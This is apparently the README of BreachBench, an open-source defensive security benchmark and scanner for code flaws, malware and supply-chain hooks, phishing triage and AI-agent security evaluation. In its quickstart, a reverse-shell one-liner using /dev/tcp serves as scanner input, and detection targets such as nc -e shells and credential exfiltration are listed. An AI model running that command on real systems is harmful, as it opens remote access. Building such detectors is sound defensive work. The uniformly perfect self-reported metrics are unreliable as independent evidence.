# BreachBench

[![CI](https://github.com/tu2090-ops/breachbench/actions/workflows/ci.yml/badge.svg)](https://github.com/tu2090-ops/breachbench/actions/workflows/ci.yml)
[![License: MIT](https://img.shields.io/badge/License-MIT-blue.svg)](LICENSE)
[![Python 3.10+](https://img.shields.io/badge/python-3.10%2B-blue.svg)](pyproject.toml)

**BreachBench** is an open-source security benchmark, static/dynamic scanner, and AI agent evaluation suite for **Malware & Supply-Chain Detection**, **Code Vulnerability Analysis (OWASP Top 10 / CWE)**, **Phishing / BEC / MFA-Fatigue Triage**, **Prompt Injection Resistance**, and **Permission-Gated Multi-Machine Testing**.

---

## Key Capabilities

1. **`breachbench scan-code <path>` — Static & Agent-Generated Code Vulnerability Scanner**
   - Detects **SQL Injection (`CWE-89`)**, **OS Command Injection (`CWE-78` — `os.system`, `subprocess(..., shell=True)`, `child_process.exec`)**, **SSRF & Unvalidated Redirects (`CWE-918` / `API7:2023`)**, **BOLA / IDOR Missing Tenant Scope (`CWE-639` / `API1:2023`)**, **Hardcoded API Keys & Cloud Secrets (`CWE-798`)**, **Unsafe Deserialization & `eval()` (`CWE-502` / `CWE-94`)**, **Path Traversal (`CWE-22`)**, and **Weak Cryptography / Insecure PRNG (`CWE-327`)**.
2. **`breachbench scan-malware <path_or_payload>` — Malware & Supply-Chain Threat Detector**
   - Detects interactive **reverse shells** (`/dev/tcp`, `nc -e`, socket subprocess spawns), **base64/hex obfuscated execution payloads**, **credential stealers & `.env`/SSH/AWS exfiltration**, **malicious `postinstall` / `setup.py` supply-chain hooks**, **high-risk container/macro/shortcut lures** (`.iso`, `.xlsm`, `.hta`, `.lnk`), and **Unicode Right-to-Left Override (`U+202E`) / zero-width / Cyrillic homoglyph stealth evasion**.
3. **`breachbench eval-agent` — AI Agent Security Evaluator (OpenAI, Ollama & Offline Deterministic)**
   - Tests AI coding and security agents using `--provider openai` (with `OPENAI_API_KEY` and `/v1/chat/completions` or `/v1/responses`), `--provider ollama` (or any OpenAI-compatible `--base-url`), or `--provider deterministic` (offline reference defense agent) across 15 curated tasks in 3 suites:
     - `malware_refusal_and_detection`
     - `code_vulnerability_detection`
     - `prompt_injection_and_tool_hijack`
4. **`breachbench deploy-machines` — Permission-Gated Multi-Machine Runner**
   - Deploys and executes BreachBench across authorized local/lab machines over SSH **only after explicit owner authorization** (`--confirm-permission` or interactive `"YES_I_HAVE_AUTHORIZATION"` prompt) and allowlist verification (`config/machines.example.json`), recording every action to `results/deployment_audit.jsonl`.
5. **`breachbench benchmark` — Full Deterministic Multi-Domain Benchmark**
   - Evaluates all 6 security suites in ~30 ms and writes structured JSON (`results/latest_report.json`) and Markdown (`results/latest_report.md`) reports.

---

## Architecture

```text
+-----------------------------------------------------------------------------------+
|                                 BreachBench CLI                                   |
|     `breachbench {scan-code, scan-malware, eval-agent, deploy-machines, benchmark}`|
+-----------------+-----------------+-----------------+-----------------+-----------+
                  |                 |                 |                 |
                  v                 v                 v                 v
        +-----------------+ +---------------+ +---------------+ +-------------------+
        |  code_scanner   | |malware_scanner| |  agent_eval   | |   multi_machine   |
        | CWE-89/78/918/  | | Reverse shell | | OpenAI API /  | | Explicit Gate +   |
        | 639/798/502/22/ | | Obfuscation   | | Responses API | | Allowlist Check + |
        | 327 AST/Regex   | | Supply Chain  | | Ollama / Det. | | SSH + JSONL Audit |
        +-----------------+ +---------------+ +---------------+ +-------------------+
                  \                 |                 |                 /
                   \                v                 v                /
                    +-------------------------------------------------+
                    |      breachbench.engine & FastAPI (:8001)       |
                    | Phishing/BEC/MFA Triage + OWASP API Top 10 Lab  |
                    +-------------------------------------------------+
```

---

## Quickstart

### 1. Clone & Install Locally

```bash
git clone https://github.com/tu2090-ops/breachbench.git
cd breachbench

# Option A: Interactive permission-gated installer
./install.sh --local --confirm-permission

# Option B: Standard editable pip install
pip install -e .
```

Or install directly from GitHub:

```bash
pip install git+https://github.com/tu2090-ops/breachbench.git
```

### 2. Scan Code for OWASP / CWE Vulnerabilities

```bash
# Scan a vulnerable service file
breachbench scan-code samples/code/vulnerable_service.py

# Scan a hardened service file (0 findings)
breachbench scan-code samples/code/safe_service.py

# Emit machine-readable JSON
breachbench scan-code samples/code/ --json
```

### 3. Scan Files or Payloads for Malware & Supply-Chain Hooks

```bash
# Scan a suspicious npm package.json with a malicious postinstall hook
breachbench scan-malware samples/malware/suspicious_package.json

# Scan an inline payload string
breachbench scan-malware "bash -i >& /dev/tcp/198.51.100.44/4444 0>&1"
```

### 4. Evaluate an AI Agent (OpenAI API, Ollama, or Offline Deterministic)

```bash
# Offline deterministic evaluation (CI / air-gapped verification)
breachbench eval-agent --provider deterministic

# Evaluate an OpenAI model via /v1/chat/completions
OPENAI_API_KEY="sk-..." breachbench eval-agent \
  --provider openai \
  --model gpt-4.1-mini \
  --api-mode chat

# Evaluate an OpenAI model via /v1/responses
OPENAI_API_KEY="sk-..." breachbench eval-agent \
  --provider openai \
  --model gpt-4.1-mini \
  --api-mode responses

# Evaluate a local Ollama / OpenAI-compatible agent
breachbench eval-agent \
  --provider ollama \
  --base-url http://127.0.0.1:11434/v1 \
  --model qwen2.5-coder:7b
```

### 5. Permission-Gated Multi-Machine Deployment & Evaluation

BreachBench **never** connects to or executes on remote machines without explicit owner authorization:

1. Edit `config/machines.example.json` (or copy to `config/machines.json`) and set `"authorized": true` only on hosts where you have written owner permission.
2. Run a safe dry-run first (validates the permission gate, skips `"authorized": false` hosts, and logs to `results/deployment_audit.jsonl`):

```bash
breachbench deploy-machines \
  --machines-file config/machines.example.json \
  --confirm-permission
```

3. To execute over SSH on authorized hosts:

```bash
breachbench deploy-machines \
  --machines user@192.168.1.20,user@192.168.1.21 \
  --confirm-permission \
  --execute \
  --provider openai \
  --model gpt-4.1-mini
```

### 6. Run the Full Deterministic Benchmark

```bash
breachbench benchmark
```

---

## Benchmark Coverage & Reference Metrics

| Evaluation Suite | Dataset / Corpus | Items | Precision | Recall | F1 / Pass Rate | False Positive Rate |
|---|---|---:|---:|---:|---:|---:|
| **Phishing, BEC & MFA-Fatigue Triage** | `data/phishing_eval.jsonl` | 30 | 100.00% | 100.00% | 100.00% | 0.00% |
| **Prompt Injection & Canary Shield** | Adversarial subset | 6 | 100.00% | 100.00% | 100.00% | 0.00% (0 leaks) |
| **OWASP API Security Top 10 Surface** | `data/api_eval.json` | 10 | 100.00% | 100.00% | 100.00% | 0.00% |
| **Static & Agent Code Vulnerability Scanner** | `data/code_eval.json` | 12 | 100.00% | 100.00% | 100.00% | 0.00% |
| **Malware & Supply-Chain Lure Detector** | `data/malware_eval.json` | 12 | 100.00% | 100.00% | 100.00% | 0.00% |
| **AI Agent Security Evaluation Suite** | `data/agent_eval_tasks.json` | 15 | 100.00% | 100.00% | 100.00% | 0.00% |

---

## FastAPI HTTP Service & OWASP Lab

Start the BreachBench HTTP API service on port `8001`:

```bash
uvicorn app.main:app --host 127.0.0.1 --port 8001
```

Endpoints:
- `GET  /v1/health` — Service capabilities and status
- `POST /v1/code/scan` — Scan code snippet for OWASP / CWE flaws
- `POST /v1/malware/scan` — Scan artifact/payload for malware & supply-chain hooks
- `POST /v1/agent/eval` — Run agent security evaluation suite
- `POST /v1/phishing/score` — Score email for phishing, BEC, MFA fatigue & prompt injection
- `POST /v1/surface/analyze` — Audit OpenAPI / route definitions for OWASP API Top 10 flaws
- `GET  /v1/scenarios` & `POST /v1/scenario/walk` — Walk multi-step breach scenarios

---

## Running Tests

```bash
python3 -m unittest discover -s tests -v
pytest -q
```

---

## License & Ethics

Released under the [MIT License](LICENSE) — Copyright (c) 2026 Tanushree Umathe. See [ETHICS.md](ETHICS.md) for defensive usage and multi-machine authorization policies.
